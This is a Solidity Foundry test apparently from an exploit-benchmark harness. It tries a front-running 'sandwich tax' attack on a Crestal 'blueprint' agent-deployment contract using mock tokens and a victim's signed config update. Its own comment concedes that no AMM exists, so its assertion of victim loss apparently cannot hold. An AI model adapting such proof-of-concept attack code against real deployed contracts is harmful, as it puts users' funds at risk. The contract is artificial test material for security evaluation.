// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9116_L08_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    uint256 constant COST = 100e18;
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();
        _setupVictim(victim);

        bytes32 pid = keccak256("project");
        bytes32 reqId = _createAgent(victim, pid);

        string memory newConfig = "updated";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, newConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker attempts front-run: no AMM exists in the protocol, so no price impact is possible
        vm.prank(attacker);
        blueprint.setWorkerPublicKey("attacker");

        uint256 victimBefore = mockToken.balanceOf(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, newConfig, sig);
        uint256 victimAfter = mockToken.balanceOf(victim);

        // Assert sandwich tax: victim should lose more than the fixed cost
        assertGt(victimBefore - victimAfter, COST, "no sandwich tax extracted");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _setupVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address victim, bytes32 pid) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithToken(pid, "proposal", WORKER, "url", address(mockToken));
    }
}
